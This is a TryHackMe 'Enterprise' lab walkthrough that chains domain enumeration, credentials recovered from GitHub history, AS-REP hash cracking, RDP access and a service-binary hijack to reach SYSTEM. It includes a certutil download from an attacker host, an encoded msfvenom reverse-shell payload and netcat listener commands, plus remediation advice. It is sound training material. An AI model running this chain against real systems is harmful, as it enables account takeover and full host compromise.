# Enterprise — TryHackMe Walkthrough

A walkthrough of the **Enterprise** room on TryHackMe, covering Windows domain reconnaissance, SMB and RPC enumeration, discovery of an Atlassian portal, credential recovery from GitHub commit history, Active Directory account and Kerberos enumeration, remote access through RDP, and privilege escalation through a misconfigured Windows service.

The initial Nmap scan identifies a Windows domain environment with SMB, RPC, RDP, and web services exposed. SMB enumeration does not immediately provide readable files, so the assessment moves back to web enumeration. An Atlassian portal is identified on port `7990`. The report hypothesizes an SSO-backed login and investigates the organisation's move to GitHub. A repository and its earlier commits expose credentials that can be used to continue domain enumeration.

Using the recovered account (`nik`), the report enumerates RPC/SMB and performs Kerberos-related checks against the domain controller. It obtains a crackable Kerberos hash and recovers the associated password. The credentials are then used to establish an RDP session and retrieve the user flag.

For privilege escalation, the report transfers and runs WinPEAS. Enumeration highlights a service-related weakness. The report generates a Windows reverse-shell executable, transfers it to the `Zero Tier` application directory, and manipulates the `zerotieroneservice` service. The listener receives a shell running as `NT AUTHORITY\\SYSTEM`, allowing retrieval of the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, callback addresses, and flags are lab-specific. Recovered credentials and flag values are not repeated in the README text; original screenshots may still show lab evidence.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Enterprise |
| Difficulty | Hard |
| Operating System | Windows Server 2019 (Windows build 17763 indicated by the RDP session) |
| Machine Type | Windows Active Directory / Domain Controller |
| Domain | `enterprise.thm` (validate against the target's actual domain configuration) |
| Primary Services | SMB, RPC, Kerberos, LDAP, RDP, HTTP |
| Web Application | Atlassian portal on port 7990 |
| Initial Credential Path | GitHub repository history / earlier commits |
| Domain Enumeration | RPC, SMB and Kerberos |
| Credential Attack | Kerberos hash extraction and offline password audit |
| Initial Access | RDP using recovered domain credentials |
| User Account | `nik` |
| Privilege Escalation | Misconfigured ZeroTier service executable/path permissions |
| Relevant Service | `zerotieroneservice` |
| Final Access | `NT AUTHORITY\\SYSTEM` |

## Scope

The assessment covers exposed Windows and Active Directory services, SMB and RPC enumeration, web discovery of the Atlassian portal, public GitHub repository and commit-history review, recovery of account credentials, Kerberos enumeration and hash auditing, RDP access, user-flag retrieval, Windows local enumeration with WinPEAS, investigation of the ZeroTier service, payload generation and transfer, service manipulation, and SYSTEM-level access.

## Objectives

- Enumerate exposed TCP ports and identify Windows and domain services.
- Enumerate SMB shares and assess whether files are accessible.
- Identify the Atlassian portal exposed on port `7990`.
- Investigate the SSO/login workflow and identify the organisation's GitHub repository.
- Review older GitHub commits for accidentally committed credentials.
- Use the recovered `nik` account to enumerate RPC, SMB, and Kerberos services.
- Obtain and audit the relevant Kerberos hash.
- Use the recovered credentials to establish an RDP session.
- Retrieve the user flag.
- Transfer and run WinPEAS for local privilege enumeration.
- Identify the service permission issue associated with ZeroTier.
- Generate and transfer a Windows reverse-shell executable.
- Stop and restart the affected service to trigger the payload.
- Verify SYSTEM-level access and retrieve the root flag.

## Skills & Tools

`Nmap` · `SMB Enumeration` · `smbclient` · `RPC` · `rpcclient` · `Kerberos` · `Kerbrute` · `Impacket` · `GetNPUsers` · `Hashcat` · `GitHub OSINT` · `Git History` · `Atlassian` · `RDP` · `WinPEAS` · `msfvenom` · `Certutil` · `PowerShell` · `Windows Service Enumeration` · `Service Permissions` · `Netcat`

## Attack Path

```text
Nmap reconnaissance
        |
        v
SMB / RPC enumeration
        |
        v
No useful files immediately accessible over SMB
        |
        v
Discover Atlassian portal on port 7990
        |
        v
Investigate SSO and GitHub migration clues
        |
        v
Find organisation GitHub repository
        |
        v
Review earlier commits and recover credentials
        |
        v
Enumerate domain services using nik
        |
        v
RPC / SMB / Kerberos enumeration
        |
        v
Obtain Kerberos hash and audit password
        |
        v
RDP login with recovered domain credentials
        |
        v
Retrieve user.txt
        |
        v
Transfer and run WinPEAS
        |
        v
Identify ZeroTier service permission weakness
        |
        v
Generate and transfer Windows payload
        |
        v
Manipulate zerotieroneservice
        |
        v
SYSTEM reverse shell
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies a Windows domain environment with several exposed services, including web, SMB, RPC, and Remote Desktop. The scan also provides Windows host and domain information useful for subsequent Active Directory enumeration.

Prioritise the services that can reveal domain information or expose applications:

| Service | Purpose / Assessment Focus |
|---|---|
| HTTP / HTTPS | Web application and portal enumeration |
| SMB (445) | Share and domain information enumeration |
| MSRPC (135) | RPC endpoint and account enumeration |
| NetBIOS (139) | Windows networking information |
| RDP (3389) | Remote interactive access after credential recovery |
| Kerberos (88) | Domain authentication and account enumeration |
| LDAP (389) | Active Directory directory information |
| Atlassian portal (7990) | Web-based authentication and organisation clues |

Use the exact port and service results from the target's Nmap output when reproducing the assessment.

![Enterprise walkthrough evidence 01](assets/enterprise-stage-01.png)

### 2. SMB Enumeration

Enumerate available SMB shares:

```bash
smbclient -L //<TARGET_IP>/ -N
```

The report attempts to inspect the discovered shares, but the files cannot be opened with the access available at this stage. This does not end the assessment: the next step is to return to the exposed web services and enumerate the application on port `7990`.

![Enterprise walkthrough evidence 02](assets/enterprise-stage-02.png)

### 3. Discover the Atlassian Portal on Port 7990

The report identifies an Atlassian portal exposed on port `7990`. Open the service in a browser:

```text
http://<TARGET_IP>:7990/
```

The screenshot shows the Atlassian login page. The report considers whether the portal uses SSO and whether a valid username/email address can be discovered.

![Enterprise walkthrough evidence 03](assets/enterprise-stage-03.png)

### 4. Investigate Usernames and the GitHub Migration

The report initially considers username enumeration with Kerbrute and tests the authentication workflow. The first enumeration attempts do not produce a useful username. A response in the workflow indicates that the organisation has moved to GitHub.

Rather than continuing to guess usernames, the assessment follows this clue and searches for the organisation's GitHub repository. The repository is identified and inspected for historical information.

The screenshot below shows the Atlassian login context and the transition to GitHub-based investigation.

![Enterprise walkthrough evidence 04](assets/enterprise-stage-04.png)

### 5. Review GitHub Repository History

The report locates a relevant GitHub repository and reviews its commit history. Older commits are important because credentials or configuration values removed from the latest version can remain available in repository history.

The screenshot shows the repository and the relevant historical content.

![Enterprise walkthrough evidence 05](assets/enterprise-stage-05.png)

The report then inspects earlier commits and identifies credential material that can be used for further domain enumeration. The recovered password is not copied into this public README.

![Enterprise walkthrough evidence 06](assets/enterprise-stage-06.png)

**Security lesson:** deleting a secret from the latest version of a repository does not remove it from Git history. If credentials have been committed, revoke and rotate them immediately, then review forks, clones, logs, and any other copies.

## Active Directory Enumeration

### 6. Enumerate Domain Services with the Recovered `nik` Account

With the recovered credentials, the report continues enumeration using the `nik` account. The assessment focuses on RPC, SMB, and Kerberos to identify domain users and authentication weaknesses.

Examples of common enumeration commands include:

```bash
rpcclient -U '<DOMAIN>/nik%<PASSWORD>' <TARGET_IP>
```

```bash
smbclient -L //<TARGET_IP>/ -U '<DOMAIN>/nik'
```

The exact domain name and credential syntax should be taken from the lab environment. The screenshot records the RPC/domain enumeration output.

![Enterprise walkthrough evidence 07](assets/enterprise-stage-07.png)

### 7. Enumerate Domain Accounts and Kerberos

The report uses the recovered account to enumerate domain information and investigate Kerberos authentication. Kerberos-related enumeration can identify accounts with configurations that expose crackable ticket material.

The following tools are relevant to this stage:

- `rpcclient` for RPC-based domain enumeration.
- `smbclient` / Impacket for SMB access and domain checks.
- `kerbrute` for username and Kerberos account enumeration.
- Impacket's `GetNPUsers.py` for checking accounts susceptible to AS-REP roasting, where applicable.

A generic AS-REP enumeration example is:

```bash
impacket-GetNPUsers <DOMAIN>/ -usersfile <USER_LIST> \
  -dc-ip <DOMAIN_CONTROLLER_IP> -format hashcat
```

The report's screenshots show the account enumeration and Kerberos-related output used to progress to hash recovery.

![Enterprise walkthrough evidence 08](assets/enterprise-stage-08.png)

### 8. Obtain and Audit the Kerberos Hash

The report obtains a Kerberos hash and performs an offline password audit. The screenshot shows the hash material and the cracking workflow.

A generic Hashcat example for an AS-REP hash is:

```bash
hashcat -m 18200 <HASH_FILE> <WORDLIST_PATH>
```

Use the correct Hashcat mode for the exact Kerberos hash format obtained. Do not assume all Kerberos ticket/hash types use the same mode.

The recovered password is omitted from this README because it is a lab credential and should not be published as reusable authentication material.

![Enterprise walkthrough evidence 09](assets/enterprise-stage-09.png)

The following evidence shows the subsequent authentication or hash-audit output.

![Enterprise walkthrough evidence 10](assets/enterprise-stage-10.png)

![Enterprise walkthrough evidence 11](assets/enterprise-stage-11.png)

## Initial Access

### 9. Establish an RDP Session

After recovering the required domain credentials, the report connects to the Windows target over RDP. The screenshot shows the interactive Windows desktop session.

A typical FreeRDP command is:

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /cert:ignore
```

Use the correct domain-qualified username if the target requires it. Avoid placing real passwords directly in shell history.

![Enterprise walkthrough evidence 12](assets/enterprise-stage-12.png)

### 10. Retrieve the User Flag

Once the RDP session is established, the report opens a command prompt and retrieves the user flag from the relevant user profile.

The screenshot shows the command prompt and user-context evidence. The flag value is intentionally not repeated in the README text.



## Windows Privilege Escalation

### 11. Transfer and Run WinPEAS
![Enterprise walkthrough evidence 13](assets/enterprise-stage-13.png)

The report transfers `winPEASx64.exe` to the target and runs it to enumerate local privilege-escalation opportunities.

A typical file-transfer workflow is to host the executable from the attacking machine:

```bash
python3 -m http.server 80
```

Then retrieve it from the Windows target:

```powershell
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/winPEASx64.exe winPEASx64.exe
```

Run WinPEAS from the target:

```cmd
winPEASx64.exe
```

The report also enables coloured console output through a registry setting to make WinPEAS findings easier to read.

![Enterprise walkthrough evidence 14](assets/enterprise-stage-14.png)

### 12. Review the Service Findings

WinPEAS identifies a service-related opportunity. The report focuses on the ZeroTier installation and the permissions associated with the service executable or its installation directory.

The relevant application path shown in the report is:

```text
C:\Program Files (x86)\Zero Tier
```

The executable visible in the directory listing is:

```text
Zero.exe
```

The service is identified in the report as:

```text
zerotieroneservice
```

The exact service binary path and ACLs should be verified on the target before attempting any service-based privilege escalation. The important security condition is that a lower-privileged user can modify a binary or directory used by a service running with elevated privileges.

![Enterprise walkthrough evidence 15](assets/enterprise-stage-15.png)

![Enterprise walkthrough evidence 16](assets/enterprise-stage-16.png)

### 13. Generate a Windows Reverse-Shell Payload

The report generates a Windows reverse-shell executable using msfvenom. It configures the callback address and port for the attacking machine. The screenshots show a payload named `Zero.exe` and a callback port of `4444`.

A generic example is:

```bash
msfvenom -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=4444 \
  -f exe -a x86 --platform windows \
  -e x86/shikata_ga_nai \
  -o Zero.exe
```

The generated executable is named to match the service-related binary identified during enumeration.

![Enterprise walkthrough evidence 17](assets/enterprise-stage-17.png)

### 14. Transfer the Payload to the ZeroTier Directory

The report hosts the generated executable on the attacking machine and transfers it to the target. The screenshot shows the Windows file browser and the payload being placed in the ZeroTier application directory.

The relevant location shown in the report is:

```text
C:\Program Files (x86)\Zero Tier
```

The payload must be placed at the exact service binary path identified during enumeration. Verify the configured service path and permissions rather than relying only on the directory name.

![Enterprise walkthrough evidence 18](assets/enterprise-stage-18.png)

The following screenshot shows the directory listing and the `Zero.exe` executable.

![Enterprise walkthrough evidence 19](assets/enterprise-stage-19.png)

### 15. Start the Listener and Manipulate the Service

Start a Netcat listener on the callback port configured in the payload:

```bash
nc -nvlp 4444
```

The report then stops and starts the ZeroTier service from an elevated or otherwise permitted command context:

```powershell
Stop-Service -Name "zerotieroneservice"
Start-Service -Name "zerotieroneservice"
```

The original report uses PowerShell service commands. The listener is kept running while the service is restarted.

![Enterprise walkthrough evidence 20](assets/enterprise-stage-20.png)

![Enterprise walkthrough evidence 21](assets/enterprise-stage-21.png)

### 16. Verify SYSTEM Access

When the service launches the replacement executable, the listener receives a new Windows shell. Verify the execution context:

```cmd
whoami
```

The report confirms:

```text
nt authority\system
```

This demonstrates successful privilege escalation from the initial user context to SYSTEM.

![Enterprise walkthrough evidence 22](assets/enterprise-stage-22.png)

### 17. Retrieve the Root Flag

With SYSTEM-level access, navigate to the Administrator Desktop and retrieve the root flag:

```cmd
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot shows the root flag being read from the Administrator Desktop.

![Enterprise walkthrough evidence 23](assets/enterprise-stage-23.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| SMB shares not accessible with initial context | Informational | Requires alternative enumeration paths |
| Atlassian portal exposed on port 7990 | Medium | Exposes an authentication surface and organisation metadata |
| Credentials recoverable from GitHub commit history | Critical | Exposes credentials that may grant access to internal domain services |
| Kerberos authentication material exposed to offline password auditing | High | Can lead to recovery of domain account passwords |
| RDP accessible with recovered credentials | High | Provides interactive access to the Windows host |
| Weak permissions on ZeroTier service binary or directory | Critical | Allows a lower-privileged user to influence code executed by a privileged service |
| SYSTEM-level shell obtained | Critical | Demonstrates full compromise of the Windows host |

## Remediation Recommendations

- Treat credentials committed to Git repositories as compromised, even after they are removed from the latest revision.
- Revoke and rotate exposed credentials immediately; review repository history, forks, clones, and CI logs.
- Use secret scanning and pre-commit controls to prevent credentials from entering source control.
- Enforce MFA and strong authentication for Atlassian, GitHub, RDP, and other administrative services.
- Restrict access to internal portals and remote-access services to trusted networks.
- Review SSO configuration and avoid relying on username obscurity as an authentication control.
- Harden Active Directory and Kerberos configurations; disable unnecessary legacy authentication settings.
- Use long, unique passwords and monitor for password spraying and offline cracking indicators.
- Apply least-privilege permissions to SMB shares and domain accounts.
- Ensure service executables and their parent directories are writable only by trusted administrators.
- Verify service binary paths and ACLs during security reviews.
- Avoid running unnecessary services with LocalSystem privileges.
- Monitor service configuration changes, executable replacement, and unexpected service restarts.
- Use endpoint detection and response to detect suspicious service-child processes and reverse-shell behavior.
- Rotate credentials and investigate persistence after any confirmed domain or SYSTEM-level compromise.

## References

- [TryHackMe — Enterprise](https://tryhackme.com/)
- [Impacket](https://github.com/fortra/impacket)
- [Kerbrute](https://github.com/ropnop/kerbrute)
- [Hashcat](https://hashcat.net/hashcat/)
- [WinPEAS — PEASS-ng](https://github.com/peass-ng/PEASS-ng)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Microsoft — Windows Services](https://learn.microsoft.com/en-us/windows/win32/services/services)
- [Git — Viewing Repository History](https://git-scm.com/docs/git-log)
- [Microsoft — RDP](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/)

---

*All 23 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, SMB enumeration, Atlassian/service enumeration, Atlassian login page, GitHub repository, historical commit evidence, RPC/domain enumeration, Kerberos/user enumeration, hash evidence, password-audit/authentication output, RDP desktop, user-context command prompt, user-flag evidence, WinPEAS output, service findings, ZeroTier-related enumeration, msfvenom payload generation, payload placement, ZeroTier directory listing, Netcat listener, service stop/start commands, SYSTEM shell, and root-flag retrieval. Commands use placeholders for target and callback addresses. Validate the exact domain name, service binary path, and ACLs against the lab target before reproducing commands.*
